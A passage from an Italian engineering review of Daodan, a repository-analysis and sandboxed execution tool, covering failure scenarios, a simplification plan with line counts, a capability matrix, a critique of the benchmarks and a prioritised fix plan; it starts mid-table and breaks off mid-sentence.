| 37 | Venv condivisi o già presenti | Un venv per cartella in `/daodan/state/venvs/<cartella>`; quello della radice è la cartella stessa (`preparation/python.py:56,206`; M general: «environment at: /daodan/state/venvs»). Un progetto annidato senza manifest usa quello del genitore (12). Un `venv/` committato è potato dall'inventario (F1). `uv run` ne crea un altro (14) | **No** (FV; M per 14) | Import mancanti o venv doppio senza gap; una cartella `lib/` o `bin/` accanto a un pyproject radice finisce dentro il venv della radice (IP) |
| 38 | Comandi equivalenti in forme diverse (`npm test`/`npm run test`, `pytest`/`python -m pytest`, tox che chiama pytest) | `_declared:461-472` tiene il primo per `(cwd, runner)`; `_same` senza argv per `ci`; il piano combinato assorbe tox e il pytest annidato | **No** (M py1 R1-4, M py2 R4-py2-1) | Una sola alternativa; la forma della CI è persa senza ricevuta |
| 39 | Build non dichiarate (asset generati, TypeScript da compilare, build scelta dalla persona) | Build solo se il modello dice `needs_build`; la build della persona è ignorata | **No** (M py2; TypeScript IP) | Start che fallisce senza dire che mancava una build |
| 40 | App che avviano altri processi (supervisore, figli con `setsid`) | `members()` segue il gruppo di processi; i figli con `setsid` ne escono: il loro listener è «other», non sono fermati né elencati | In parte (FV) | «no local address», processi lasciati senza menzione (R4-RUN-2) |
| 41 | Servizi già presenti sulla porta dichiarata | Il possesso della porta è verificato solo per il web (`runner.py:370`); per gli altri `canConnect` sulla porta | No per i non web (FV, effetto IP) | Start «ready» perché risponde un altro processo |
| 42 | Porte dinamiche (scelte a runtime, `0.0.0.0` stampato) | Porta dal processo solo con la verifica HTTP del web e con un solo listener; `PRINTED` accetta solo `localhost`, `127.0.0.1` e `[::1]` (`app.cjs:19`) | In parte (FV) | Web: porta trovata via `/proc`; altri: «no local address» dopo 90 s |
| 43 | Preparazione parziale (il restore di un modulo fallisce) | Restore per cartella con `DAODAN-RESTORE-FAILED` e gap `restore_failed`; il prepare continua (`set -u`, senza `-e`). L'APT invece ferma tutto (4) | Sì (FV) | Gap per modulo; con l'APT nessun modulo avviato |
| 44 | Evidenze contraddittorie (CI contro manifest, statico contro osservato, fork contro Renovate) | Pin e intervallo in conflitto danno un gap; il join del pre-map per rango produce conflitti di versione spuri (IP); i conflitti statico/osservato sono taciuti con `none` (R3-S89-1) | In parte (FV) | Gap per le toolchain; nulla per l'osservato |
| 45 | Cambio di branch o di commit | App: una cartella e un'analisi per commit, nessun riuso fra commit. MCP e hook: stesso albero, e un checkout durante l'analisi dà uno snapshot ibrido etichettato col commit iniziale (R3-S12-10, IP). Le scelte che non corrispondono più a un'alternativa danno `chosen_command_gone` (25) | Sì nell'App; no per lo snapshot ibrido (IP) | Analisi completa a ogni commit |
| 46 | Modifiche a manifest, lockfile, CI o script | Invalida ciò che sta nell'inventario (`inventory_digest`); `.nvmrc`, `.tool-versions`, `go.sum`, `Gemfile.lock` e `.devcontainer/*` sono fuori inventario e non invalidano (R3-9); la versione di Daodan nemmeno (27) | **No** per i file fuori inventario (FV) | Pre-map e comandi dello stato precedente |
| 47 | Esecuzione interrotta e ripresa | Un'interruzione dà `step.failed` «interrupted» col rimedio; Kiri rimuove i resti per nome; nessuna ripresa a metà; senza `pipeline_complete` il pass riparte; i comandi completati sullo stesso snapshot sono riusati (`execution_cache`), salvo quelli con un gap d'ambiente | Sì (FV) | «run the analysis again: this step did not end»; un pass in attesa di rete attende senza limite (F15, IP) |
| 48 | Statico poi dinamico | Con `run_commands` il pass riparte anche su uno store fresco: i passi statici rispondono freschi e gira il 7 (`ensure_edges`); il passo 8 unisce lo store, comprese le righe di una corsa precedente (21) | **No** (M py2) | `graph.ready` con osservazioni non di questa corsa |
| 49 | Riapertura del progetto o `.daodan` ricevuto | Un file spostato o ricevuto non porta approvazioni locali (`egress.approved`); dopo un «No» le righe osservate restano nella mappa senza provenienza (R2-RUN-6) | In parte (FV) | Scelte da riconfermare (corretto); osservazioni vecchie presentate come correnti |
| 50 | Differenze App/MCP/CLI | `fast_scan` in App, MCP e hook, non in CLI; `run_commands` App `{none, chosen}`, MCP e CLI `{none, preselected}`; approvazioni degli host solo nell'App; cache `explore.json` solo fuori dall'App; `set_command` di MCP scrive il `.daodan` | **No**: differenze non dichiarate (FV) | Esiti diversi per lo stesso commit secondo la superficie |
| 51 | Isolamento, dati non attendibili, autorizzazioni | Codice del progetto solo in Kiri; Git sull'host con `core.fsmonitor=false` e `core.hooksPath=/dev/null` (`tree_scope.py:56`); «untrusted data» solo nel prompt di `hosts`; MCP del motore in sola lettura. Ogni host pubblico chiede «una volta» o «no» per analisi; `--dangerously-allow-all-hosts` è scritto nel journal. La sessione egress è per progetto, non per analisi (26); l'host canonico è chiuso senza richiesta (C12.3); `pinned` contatta il registry dall'host (R1-16) | Sì per l'isolamento (M); in parte per le autorizzazioni (FV) | Richiesta di rete nell'App; l'iniezione cambia solo le proposte, mai preselezionate (23) |

Le righe 33-51 coprono gli scenari della richiesta non trattati sopra; dove non è indicato M, l'evidenza è la lettura del
codice a `199f9723` o le note R1-R3 citate.

---
## F. Piano di semplificazione

Criterio: il codice custom deve tendere a zero (AGENTS.md:33).
- **Certe**: codice morto, solo di test, alias, duplicati il cui sostituto esiste già nel repository. Si possono
  togliere senza cambiare il comportamento.
- **Condizionate**: servono una decisione del proprietario, la valutazione scritta di uno strumento ufficiale, una prova
  di equivalenza su Modal, oppure la correzione di un finding che viene prima.

I numeri sono le stime nette di R1 su `ca66dcc4`, con le sovrapposizioni contate una volta. Dove indicato sono state
ricontate a `199f9723` o corrette dalla R4.

### F.1 Che cosa fare, per categoria

| Categoria | Interventi |
|---|---|
| **Eliminare** | `sandbox_factory.py` (112 righe ricontate, nessun comportamento proprio); API solo di test di `egress_proxy`, `egress.resolve`, `secrets.check/find_env_shell`; ramo dict di `source_reader.graph_packet` e `_no_links`; `engine_tools.python_environment` (ramo morto); alias `boxes/` e `DAODAN_BOX*`; mirror e `npm_*` di `indexers/runtime.py`; `entries.residual` (non gira in produzione, R3-16); `analyzer_strategy.ContainerPolicy` e il codice morto dell'elenco S6 (`out["prepares"]`, `proposed_by`, `exists`, `declarations`, `root`). |
| **Spostare fuori dal prodotto** | `delegated_tasks/module_commands.py` e `module_graph.py` (533 + 279 righe ricontate) in `benchmarks/`; tuple DOM di Playwright (`control_coverage.js` 165 + `playwright_controls.cjs` 199 + plumbing), che rendono «observed» uno step senza dati nella mappa (condizionata a D16/R1-28); `passive.py` (164) e i rami ZAP, che non hanno un produttore raggiungibile (condizionata a una decisione sulla spec ZAP). |
| **Accorpare** | Tre copie della regola «file inventariato» in `inventoried_paths` (F1). Quattro preparazioni Python in una funzione per unità (F4). Due algoritmi dell'ambiente dei test in uno (F6, R1-13). Tre regole «il comando avvia il runner» in `test_runners` (R1-18). Sei impronte di cache in una sola: versione del pacchetto per le wheel, hash solo in sviluppo (R1-9 come corretto da R4). Otto tabelle di ecosistemi in `ecosystems.py` (R1-19). Tre regole per il gestore Node in una (R4-DEP-1). Una classificazione transitorio/deterministico per tutti i record (F8). Una sola lista degli ingressi per App, MCP e mappa (R3-20). |
| **Riutilizzare i dati che Daodan ha già** | `preparation/node._workspaces/_lerna*` sostituiti dai fatti del pre-map, **solo dopo F7** (circa 200 righe). Il passo 9 legge `technologies` invece di riderivare (`security/inventory`). Le `starts` del pre-map come righe d'ingresso (F13). `deps` del pre-map nelle righe di verifica (F4). `libzbar.so.0 → libzbar0` già in `libraries.tsv` per nominare il rimedio nei gap (F11). |
| **Delegare agli strumenti ufficiali** | `dpkg-query` dopo APT (F2). `pnpm ls -r --json`, `yarn workspaces list --json` (F7). `pytest --junit-xml` al posto della lettura del terminale e `--collect-only` per le suite annidate (R1-27, R4-py2-1). `make -pn` e il cobra di Compose al posto delle tabelle di opzioni (circa 70 righe). `depType`/`datasource` di Renovate al posto di `manager_ecosystems` (R3-25). Gradle che stampa le dipendenze invece di tre lettori di testo (R3-15). `uv.lock` invece di `uv tree`. PyYAML per il landscape CNCF. `rawjson` di BuildKit. Valutazione scritta di osv-scanner offline contro `security/` (9 file, 1.277 righe ricontate; D17). BuildKit `--target` al posto di `docker_build.plan` (circa 300 righe): è un cambio di architettura e serve prima la valutazione scritta (R4). |
| **Lasciare invariato** | L'isolamento in Kiri e il principio «proposte mai preselezionate». `workflow_linux.mjs` con `@actions/expressions` (strumento ufficiale; va esteso, non tolto). La grammatica Bash di tree-sitter per `system_packages`. `app.cjs` `listenerPort`/`waitReady` (`/proc`), `login_wall.cjs`, `explore.cjs`. `preparation/libraries.py` con `system-libraries.tsv`. Noir per le rotte. BuildKit per le immagini. `ecosystems.py`. I lettori a mano di Ruby, Swift, Mix, Zig e HCL, dove lo strumento ufficiale eseguirebbe codice del progetto (con la nota di valutazione mancante). |
| **Aggiungere solo se indispensabile** | Verifica dei pacchetti APT (circa 15 righe, IP). Gap al posto dei silenzi: `ci_not_read`, servizi con condizione, `test_not_offered`, `observed-earlier`, `system_prerequisites_not_applied`, `entry_points_not_read` (poche righe ciascuno). Status della sonda nel record (circa 10). Ricevuta `partial` (circa 10). Avvio in background dei backend scelti (stima 50-100, IP; in alternativa un solo gap). Sorgente pnpm/Yarn nel container (stima 80-120, IP; in alternativa un gap e una riga del registro). Nessun nuovo sottosistema. |

### F.2 Righe eliminabili per componente

| Componente | Certe | Condizionate | Condizione e note |
|---|---|---|---|
| Stack e registro | ~60 | ~95 | Regex CNCF → PyYAML; `stack_recognition.perimeter` dopo una prova su Modal. In più 2.678 righe di dati (`support`) |
| Moduli e pre-map | ~130 | ~675 | Dichiarazioni (~425) dopo la scelta della fonte (F12); `enrich_with_premap` (~250) ridotto |
| CI | ~95 | ~270 | Interprete GitLab (~200; 272 righe ricontate) da misurare o ridurre a gap (D18); opzioni Compose e make (~70) |
| `docker_build.plan` | — | ~300 | BuildKit `--target`: cambio d'architettura, serve una valutazione scritta |
| Comandi | ~150 | ~730 | `module_commands` e `module_graph` (812 righe ricontate) in `benchmarks/` |
| Preparazione | ~220 | ~465 | `node._workspaces` (~200) solo dopo F7; `python_prep` (~70); `.properties` (~55); unificazione Python (~140) con F4 |
| Dynamic | ~50 | ~750 | Tuple DOM (~450; 364 nei due file ricontati); ZAP (~150; `passive.py` 164); ambiente dei test (~70) con F6; `joined` (~45); Aspire (~35) |
| Kiri | ~420 | ~170 | `sandbox_factory` (112 ricontate) e API solo di test fra le certe; `_build_image_once` (~120) e `_buildkit_failure` (~50) condizionate; `pinned` (~48) condizionato a D22 |
| Orchestrazione e passo 9 | ~80 | ~1.000 | osv-scanner da valutare (D17) |
| Static | ~260 | ~220 | `analyzer_strategy` e `link_strategies` (289 righe ricontate; ~195 nette) |
| Trasversale: impronte di cache | ~60 | — | Sei meccanismi in uno (con la correzione R4) |
| **Totale** | **~1.525** | **~4.675** | **~6.200 righe**, di cui ~1.000 legate alla sola decisione su osv-scanner |

Le correzioni della sezione H aggiungono stime prudenti di 300-500 righe (IP). Ne tolgono 400-700 fra quelle
condizionate, perché accorpano i doppioni (F1, F4, F6, F8). Il saldo netto degli interventi P1 è quindi negativo.

### F.3 Il fork `v1.27.6-daodan.15` e le funzioni diventate superflue

Daodan fissa `1.27.6-daodan.15` (`stack_analyser.py:26`) e lo lancia con `--evidence-only`. Il fork ha 85 commit,
1.015 file e +38.768/−9.989 righe da `v1.27.6`; il registro ha 3 righe e nessuna PR a monte (F17).
- **Che cosa aggiunge la `.15`:** i candidati dinamici degli host (`hostHints` con `basis`) e il contratto di evidenza
  impacchettata. I candidati vanno solo al task `hosts` (`stack_recognition.py:209`, `delegated_tasks/hosts.py:45`),
  il cui risultato legge soltanto `runtime_stack` di MCP e CLI. Nel fork c'è anche una regola propria di Daodan
  (`src/rules/spec/hosts/index.ts:28-38`, schema `daodan/service-registry/` alla riga 36), contro la regola dei fork.
- **Che cosa del fork rende superfluo codice di Daodan:**
  - `declarations` (15 ecosistemi) duplica 5-8 lettori del pre-map: 338 siti identici nel benchmark
    `box-context/dependency-sources`. Le ~425 righe di F.2 si tolgono solo dopo la scelta della fonte (F12, misura su
    più progetti).
  - `stack_recognition.perimeter` è quasi inerte sulla copia verificata, ma il suo `skipDirs` spegne
    `IGNORED_DIVE_PATHS` del fork (R3-11): si toglie solo dopo una prova su Modal (F.2, «Stack e registro»).
  - Il parametro `declarations` di `stack_analyser.run` non ha chiamanti in produzione (S6-declarations, certo).
  - L'albero `childs` e il `type` del fork sono scartati, mentre Daodan rideriva componenti e categorie
    (`build_units`, `technologies.derive`, `registry_build.CATEGORY_OF_TYPE`): sostituirli è un'ipotesi non misurata
    (IP).
- **Che cosa del fork Daodan perde invece di usare:** le regole di cartella (`.github/`, `.circleci/`, `.jenkins/`),
  scartate come `evidence_outside_snapshot` (R3-10, F1); hosting (`deploymentConfig`) ed `edges` dei componenti.

---

## G. Capacità effettive

Legenda: **D** dimostrato (Modal/Kiri o benchmark sul percorso, indicato); **P** plausibile dal codice; **N** no
(difetto riprodotto o assenza verificata). La matrice R3 è corretta con le prove R4.

### G.1 Matrice per tipologia di progetto

| Tipologia | Discovery | Dipendenze | Installazione | Build | Test | Avvio | Osservazione | Evidenze | Limiti |
|---|---|---|---|---|---|---|---|---|---|
| Web frontend (SPA/MPA, dev server) | D (npm_start, framework, Noir) | D (npm, Renovate, lock); N per i legami pnpm/Yarn | D (restore Node) | D (`needs_build`); N per la build della persona senza `needs_build` (M) | P (osservatore JS) | D (M kiri1, anche solo su `::1`); N con la radice 5xx (M) | D per pagine e press (M kiri1); P per l'attribuzione press → funzione (`handler_id` non dimostrato su progetti reali) | kiri1 (`v6`: 2 pagine, 2 press); ui-flows-auth 4/10 a `8c57f8a` | Radice 5xx (F5); pagine solo da Next/Nuxt; ricevuta `total` con richieste fallite (M) |
| Full-stack (SSR, frontend + backend) | D (start singoli) | D | P | P | P | **N** se `/` dipende dal backend o da un'API (M kiri1; sveltekit-realworld su Kiri) | **N**: backend fermato, frontend `total` (M kiri1) | kiri1 r500, api+web | F5 |
| Backend/API | P (script Node, Compose; Python web solo con modello e persona); N per `setup.cfg` (M) | D | D | P | P | D (TCP, HTTP `<500`) | N (nessuna esplorazione; recorder solo se un client chiama) | module-runtime 51/234 (a `117b77a4`, solo prontezza) | Porta solo per il web; F13 |
| GUI Python (Tkinter, PySide, PyQt, CTk) | P (`gui-scripts`, `[project.scripts]`), D con modello e scelta; N per `setup.cfg` (M) | D; N per gli extras di test (M) | D (venv, `ldd`, Xvfb); N per ctypes (M G8) e per gli step `python …` (M G6) | n/a | N per i test Qt dall'osservatore (FV, effetto IP); test rosso blocca lo start (M) | D (finestra visibile, M kiri1) | **N**: finestra non letta; un dialogo d'errore = `total` (M) | kiri1 tk; module-runtime run 48852140626 (ctk-theme-builder, fluent-m3u8, commit vecchio) | F4, F5, F11, F13 |
| Desktop Electron | D (main e dipendenza) | P | P | P (`build_failed` misurato su un progetto) | P | P (mai visto partire) | P | `electron-workspace.md`: `build_failed` | Nessun avvio riuscito |
| Desktop Tauri | D (script `tauri`) | P | **N** per WebKitGTK `-dev` se manca dall'immagine (FV, effetto IP) | P | P | P | P | `tauri-start.md`: «Not measured» | F2, F18 |
| CLI | P (Cargo `bin`, `[project.scripts]`); N per Go, JVM, .NET, npm `bin` e `setup.cfg` (M per `setup.cfg`) | D | D | P | P | **N**: un'uscita 0 è `app_not_started` (M kiri1) | N | kiri1 cli; priorities.md P1 n. 7 (11 progetti) | F5, F13 |
| Worker (Celery, consumer, cron) | P (decoratori: solo col modello) | D | D | P | P | **N**: `port_not_declared` dopo 90 s (M kiri1) | N | kiri1 worker | F5 |
| Monorepo | D con npm workspaces + lock, Lerna, Nx, Cargo, Gradle, Maven; **N** pnpm/Yarn/Bun senza Nx/Lerna (M py1) | P (interni come esterni, M) | D (restore per gestore); N per l'annidato non dichiarato (FV) | P | N per i legami CI incrociati con `cd` (M py1) e le variabili fra moduli (M r23) | D per modulo, in serie | P | chakra-ui, 10 moduli pronti (run 48741901576) | F3, F6, F7 |
| Multiservizio (Compose) | D | D | D | D (BuildKit) | P | D (pod, porta) | P (nessun recorder) | `test_real_compose_dependency_built_by_buildkit…` (smoke) | Compose solo dichiarato non avviato (F11) |
| Multiservizio nativo (senza Compose) | D per cartella | D | D; N con APT di un modulo che ferma tutti (M kiri2) | P | P | D singolarmente | **N** (mai insieme, M kiri1) | kiri1 api+web | F2, F5 |
| Con dipendenze native (C/C++, Rust `-sys`, GTK/Qt/ALSA, eseguibili) | P | P | **D** se lo step APT dei test nomina il runner (M G1); **P/N** dietro un wrapper (M G2); **N** da Dockerfile (M G3), README (M G4), script e dati (M G5-G7), ctypes (M G8), release Ubuntu diversa (M kiri2, silenzioso) | N nel pre-map, se il `-dev` serve al configure (M R3-8) | P (APT CI legato) | P | P | general G1-G8; NormCap solo con scelta manuale | F2, F11 |

### G.2 Livelli da 1 a 9 per web e GUI Python

| Livello | Web frontend | GUI Python |
|---|---|---|
| 1 Comando individuato | **D**: script `start`/`dev` dal pre-map (kiri1); manca il comando CI dopo un altro dello stesso programma (M) | **P/D**: `gui-scripts`/`[project.scripts]` sì; `setup.cfg` no (M); col modello e la scelta della persona sì |
| 2 Dipendenze installate | **D** con npm; **N** per i legami pnpm/Yarn (M); P per più lockfile (FV) | **D** per le dipendenze di runtime; **N** per gli extras di test (M kiri1) |
| 3 Ambiente preparato | **D**; **N** con job in container o con `if` (servizi persi, M py1) e con variabili di un altro modulo (M r23) | **D** Xvfb e `ldd` per lo start desktop; **N** per ctypes (M G8), per lo step `python …` (M G6) e per `uv run` (M) |
| 4 Processo avviato | **D** (M kiri1) | **D** (M kiri1) |
| 5 Applicazione operativa | **P**: radice `<500`. La radice 5xx non è mai pronta e lo status si perde (M). Il backend fratello è già fermato (M) | **P**: «qualunque finestra visibile»; un dialogo d'errore è pronto (M) |
| 6 Interfaccia disponibile | **D**: esplorazione con `page_without_controls` e `login_not_passed`; pagine-seme dai framework solo da Next/Nuxt (FV) | **N**: `window_not_explored` sempre (FV, M) |
| 7 Osservabile | **P**: recorder Node lato server e copertura V8; senza source map le funzioni sono nominate per script (`calls_unmapped` nei quattro progetti di ui-flows-auth) | **N** per lo start (nessuna interazione); il recorder Python vale per i test dell'osservatore |
| 8 Evidenze raccolte | **P**: richieste e press sì (M), ma i press verso un backend spento sono contati come riusciti (M); `joined` mescola osservato e inferito (FV); handler non dimostrato su progetti reali | **N** |
| 9 Risultati integrati nella mappa | **P**: `write_observed` → mappa sì; righe di una corsa precedente presentate come correnti (M py2); verdetto non nella mappa (FV) | **N**: la finestra non entra in `observed-controls.json` |

### G.3 Generalizzabilità (il meccanismo Tesseract su altri casi)

- **Il meccanismo è generico nella forma.** Nessun `if` per Tesseract. I pacchetti nascono dalla grammatica Bash sugli
  `apt[-get] install` letterali e dai nomi Debian Policy. Il caso compare solo in fixture, smoke e in un test live con un
  `given` scritto a mano (`test_llm_gateway.py:412-424`).
- **Si trasferisce solo allo schema del caso noto** (M, otto progetti mai visti):
  - Riesce (G1) con un APT letterale in un job Ubuntu GitHub/GitLab il cui step dei test nomina il runner.
  - Non applica dietro un wrapper (G2, ed è il caso dello stesso NormCap: `uv run poe cicd-check`).
  - Non trova l'APT del Dockerfile (G3) né l'eseguibile del README (G4).
  - Non trova lo script dei dati (G5); lo step dei dati in CI fallisce senza `python` (G6); le proposte del modello sui
    dati sono scartate (G7).
  - Non vede le librerie ctypes (G8).
- **Il modello**, unica via prevista per ciò che il codice non trova, non ha una forma valida per i dati. Il
  comportamento col modello reale non è misurato.
- **Che cosa riceve la persona:** il sintomo grezzo (traceback nel gap), mai il requisito che Daodan potrebbe nominare.
  Il percorso per difetto di NormCap fallisce senza la scelta manuale (benchmark `module-runtime`, run `48852140626`:
  «No Tesseract binary found!»).
- **Verdetto:** Daodan funziona sui casi noti per i prerequisiti di sistema e di dati; non generalizza ancora.

### G.4 Metodologia dei benchmark

- **Aritmetica corretta.** Tutti i numeri ricalcolati a campione coincidono: box-context, runnable, ui-flows-auth,
  package-security, service-hosts, start-discovery, context-retrieval.
- **Che cosa non misurano sul codice corrente.** Nessuna proprietà centrale è misurata su `199f9723`:
  - identificazione di stack, moduli e ingressi;
  - installazione;
  - preparazione e avvio (solo `module-runtime`, a 374 commit di distanza, senza file e senza `explore`);
  - osservazione web (4 progetti a `8c57f8a`);
  - desktop e webview;
  - LLM (`commands` v8 mai misurata; `runnable` v10 adottata pur mancando la regola con Haiku; rilevazione UI senza
    benchmark);
  - passo 9.
- **Regole di decisione.**
  - Confronti A/B fra commit diversi, con una corsa per braccio.
  - Criterio di `kiri-everywhere` rilassato dopo il fallimento.
  - Regola A di `pnpm-version` non passata ma applicata.
  - Regola 3 di `ui-flows-auth` circolare: decide su `handler_id`, che senza source map non è osservabile.
  - `_reviewed_starts` sceglie le proposte con le start del catalogo come oracolo.
- **Riproducibilità.** Risultati su artefatti di Actions che scadono (`module-runtime`, `context-retrieval`), contro
  AGENTS.md. `tool-coverage` non registra il commit di Daodan. `package-security` non corrisponde a nessun file
  distribuito (0/235). `project-model` è misurato su Docker, motore vietato dall'ADR 2026-12-07.
- **Corpus.** È lo stesso `examples/` su cui si scelgono e si correggono le classi; nessun progetto mai visto.
- **Regressioni.** Nessun benchmark è rieseguito periodicamente. Due regressioni visibili nei file non sono state lette:
  sveltekit-realworld (12-01 → 12-11) e solid-hackernews (12-10 → 12-11).
- **Verdetto.** I benchmark sono onesti nei numeri e nei limiti dichiarati, ma **non sostengono** l'affermazione che
  Daodan comprenda, prepari, esegua e osservi correttamente un repository sconosciuto. `module-runtime`,
  `project-model`, `package-security` e `context-retrieval` vanno declassati da «risultato corrente» a «misura storica».

---
## H. Piano di intervento

L'ordine segue quattro criteri: prima i falsi successi e i silenzi, poi gli interventi che risolvono più finding insieme
e tolgono codice, infine le dipendenze fra interventi e le decisioni del proprietario. Le stime delle righe sono IP. I
test citati sono quelli di `prove/`; portati nel repository diventano i test di regressione.

| # | Intervento | Finding risolti | Prerequisiti | Codice tolto / aggiunto (stima) | Test di regressione | Decisione del proprietario |
|---|---|---|---|---|---|---|
| I0 | **Portare le prove nel repository.** I test R4 vanno in `tests/` (solo Modal, marcati come gli altri `real_kiri`). I 146 test di caratterizzazione vanno invertiti (affermano il comportamento corretto) e marcati `xfail` finché il finding è aperto. Corretta l'asserzione di controllo di R3-B.6. | F18 (S8.7, C07.3-4) e base per tutti | Nessuno | +test; 0 righe di prodotto | Tutti i file di `prove/` | No (lo chiede AGENTS.md) |
| I1 | **APT verificato e confinato allo step.** `dpkg-query` dopo l'installazione. Fallimento per step senza `exit 71` globale. `daodanUbuntu` solo per la release dell'immagine. Sollevamento solo se il job non ha comandi precedenti non APT. | F2 (R4-kiri2-1, R2-4, R3-24, C02.1, C02.4, C08.17) | I0 | −10 / +40 | `test_review4_kiri2.py`: `test_r4_kiri2_1_…`, `test_r2_4_…` (×2), `test_r3_24_…` (il secondo riscritto) | D1 |
| I2 | **Gap al posto dei silenzi.** Servizi dei job con condizione non valutabile o `container:`; `ci_not_read` per le CI riconosciute e non lette; wrapper che rompe il legame APT; `system_prerequisites_not_applied` nel pre-map; workspace pnpm/Yarn col gestore giusto e una riga del registro; `entry_points_not_read` per `setup.cfg`; causa «tipo non supportato» negli scarti di `check`; ricevuta `not_planned` per ogni scelta senza esecuzione; `observed-earlier`. | F3 (R3-7, R1-24, R3-25 parte), F2 (R4-GEN-2, R3-8 parte), F7 (gap), F13, F11 (causa), F6 (R3-21 ricevuta), F9 | I0 | ~0 / +80-120 | `test_review4_py1.py`: `test_r3_7_*` e `test_r3_16_*`; `test_review4_general.py`: `test_g2_…` e `test_g7_…` (causa); `test_review4_py2.py`: `test_r3_21_*` e `test_r3_29_*` | No (applica l'ADR 2026-12-12 «Unresolved conditions stay visible») |
| I3 | **Perimetro unico.** `inventoried_paths` per `compare_files`, `_verify_tree` e `_verify_source`. Potatura solo di ciò che Git ignora o Linguist dice vendored, con la cartella sempre nominata. | F1 (R1-2, R1-3, parte di R1-32) | I0 | −30 / +15 | `test_review4_py1.py`: `test_r3_1_*` (×3), `test_r3_2_…`; inversione di `test_list_files_leaves_out…` | D8 (solo per l'estensione R3-9) |
| I4 | **Una selezione e un ambiente per modulo.** Questo intervento risolve più finding di ogni altro. La verifica prende solo le righe scelte. Una funzione dell'ambiente del modulo (`PATH`, `VIRTUAL_ENV`, `UV_PROJECT_ENVIRONMENT`, `UV_FROZEN`, `deps`) per righe di verifica, step CI e start. Un solo calcolo delle variabili CI, con i conflitti come gap. L'ambiente di uno step dei test va solo al suo test. Il test rosso è un fatto. Replay, `retry` e `confirm` seguono l'insieme mostrato. Se il proprietario lo decide, la verifica riusa l'esito degli osservatori. | F6 (R2-3, R3-21, R3-22, C05.9, C06.*), F4 (R1-6, R4-GEN-1, R3-19, R1-13, R2-17, C09.*), parte di F15 | I0; D3 e D4 prima di iniziare | −200-350 (quattro preparazioni Python in una, due algoritmi d'ambiente in uno; fino a un intero percorso di esecuzione con D3) / +60-100 | `test_review4_r23.py` (4 + controllo); `test_review4_kiri1.py::test_r3_4_…`; `test_review4_general.py::test_g6_…`; `test_review4_kiri2.py::test_r3_19_…`; `test_review4_py2.py`: `test_r3_21_*`, `test_r3_22_…` | D3, D4, D14, D21 |
| I5 | **Prontezza ed esito.** Status e path della sonda nel record. Ricevuta `partial`. Prontezza su qualunque risposta (solo insieme a `partial`). Backend scelti in background, oppure un gap. Stati `completed`/`running`. Criterio del JS per i run di script, con lo specchio exit 1. | F5 (R3-5, R3-6, R3-27, R3-28, R4-kiri1-1, R1-7, R4-RUN-1..4, C10.*) | I0; D2, D5, D6 | −0 / +80-150 | `test_review4_kiri1.py` (5 + il controllo `::1`); `test_review4_kiri2.py::test_r1_7_…` | D2, D5, D6 |
| I6 | **Lettore CI completo.** Servizi indipendenti dalla piattaforma; `cd` di primo livello; ogni comando CI distinto come alternativa, senza precedenza per la build; `uses-with` come toolchain con la `working-directory`; una sola funzione «avvia il runner»; `datasource` al posto di `manager_ecosystems`. | F3 (R1-4, R4-DEP-3, R3-26, R1-18, R1-19, C03.*, C08.*) | I2 | −60-90 (`manager_ecosystems`, regole runner duplicate; GitLab con D18) / +40 | `test_review4_py1.py`: `test_r3_26_*`, `test_r1_4_*`; riesecuzione R1-A.*, R1-B.* | D18 |
| I7 | **Monorepo pnpm, Yarn e Bun.** Sorgente modello del gestore del lockfile nel container; niente pacchetti per `workspace:`; risposte registrate al posto di `MODELS["pnpm"]`. Poi tolti `preparation/node._workspaces/_lerna*` e unificata la scelta del gestore Node. | F7 (R3-3, R4-py1-1, R1-14, R4-DEP-1) | I2 (gap), D7 | −200 (dopo) / +80-120 | `test_review4_py1.py::test_r3_3_*` (×3) | D7 |
| I8 | **Esiti, freschezza ed evidenze.** Una classificazione transitorio/deterministico per record, cache degli osservatori, task e UI; contatore per i task; `hosts` fuori da `FindModules.fresh`; `observed_at` fuori dal digest; ricalcolo per sorgente; impronta di cache unica (versione e hash in sviluppo); `observed` con lo stato dell'esito; `joined` marcato. | F8, F9, parte di F14 (R1-9) | I0 | −60-100 (sei impronte in una, regole sparse) / +40 | `test_review4_py2.py`: `test_r1_5_*`, `test_r2_1_*`, `test_r3_29_*`; R3-B.6 corretto | D15 |
| I9 | **Modello e requisiti.** Argv legato alla riga citata o a FOUND/CALL; rifiuto dei wrapper di shell; FOUND per unità; risposta malformata = `stub`; motore nel digest e nel `Context`; `prepares` come comando citato da eseguire prima (step `run` opzionale); togliere `confirmed` e `gaps` se restano senza effetto; frase «untrusted data» in tutti i prompt; `hosts` fuori dalla pipeline finché non è misurato. | F10, F11 | I0; D9, D13, D23; gateway raggiungibile per misurare (D20) | −30-60 / +40-60 | `test_review4_py2.py`: `test_r3_31_*`, `test_r3_18_…`, `test_r2_2_…`; `test_review4_general.py`: `test_g5_…`, `test_g7_…`, `test_l1_…`-`test_l3_…` | D9, D13, D20, D23 |
| I10 | **Semplificazione.** Le ~1.525 righe certe (codice morto, solo di test, `sandbox_factory`, `module_commands`/`module_graph` in `benchmarks/`, alias); `ecosystems.py` unica tabella; una lista degli ingressi; le `starts` come righe d'ingresso. Poi le condizionate, secondo le decisioni. | F14, F12, F13, parte di F16 | I0; i test di comportamento dei percorsi toccati | −1.525 certe; fino a −4.675 condizionate | Test di comportamento esistenti e test di equivalenza per ogni sostituzione | D16, D17, D18, D22 per le condizionate |
| I11 | **Misura sul codice corrente.** Corsa completa di `module-runtime` con `explore=True`, `units` e `ui_record`, risultati committati e regola di decisione scritta prima: una corsa base prima di I4-I5 e una dopo. Corpus di 10-15 repository mai visti. Declassamento dei quattro benchmark storici. Esiti di Kiri al modello e al passo 9, oppure il limite scritto. | F18 (R4-BENCH-1, R3-34, R3-30) | I0; per la seconda corsa I1-I5 | +driver e risultati; 0 righe di prodotto | Il benchmark rieseguito periodicamente | D10, D16, D19 |
| I12 | **Governo e orchestrazione.** Decisione sul fork e sugli ADR in contraddizione; registro aggiornato; sessione egress per id di analisi; timeout delle attese dei pass staccati; forma del container unica con `memory.events`; servizi per cartella del modulo. | F17, F16, F15 | Decisioni | ~0 / +30 | Test di concorrenza e di memoria da scrivere | D11, D12 |

**Dipendenze principali.**
- I0 viene prima di tutto.
- I2 viene prima di I6 e I7.
- I4 richiede D3 e D4.
- I5 richiede D2, D5 e D6.
- Il punto 3 di F5 (prontezza su qualunque risposta) va solo insieme al punto 2 (ricevuta `partial`).
- La rimozione di `node._workspaces` va solo dopo I7.
- La seconda corsa di I11 va dopo I1-I5.

---

## Domande conclusive

**1. Daodan comprende davvero cosa serve a un progetto sconosciuto?**
In parte.
- **Bene:** i pacchetti di linguaggio e le toolchain hanno un proprietario unico (il pre-map) e strumenti ufficiali, e
